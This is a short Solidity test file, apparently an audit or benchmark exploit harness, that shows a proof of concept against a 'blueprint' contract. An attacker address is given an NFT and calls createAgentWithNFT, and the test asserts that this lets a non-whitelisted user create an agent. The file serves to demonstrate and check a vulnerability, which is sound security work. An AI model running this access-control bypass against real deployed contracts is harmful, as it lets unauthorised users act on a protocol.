// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L11b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal owner configuration: point to the standard NFT contract.
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        // Attacker is not whitelisted, yet createAgentWithNFT performs no
        // whitelist check — only NFT ownership. A non-whitelisted NFT owner
        // can therefore create an agent.
        bytes32 pid = keccak256("attacker-project-l03");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid, "proposal", address(0x1234), "https://example.com", 1
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
    }
}
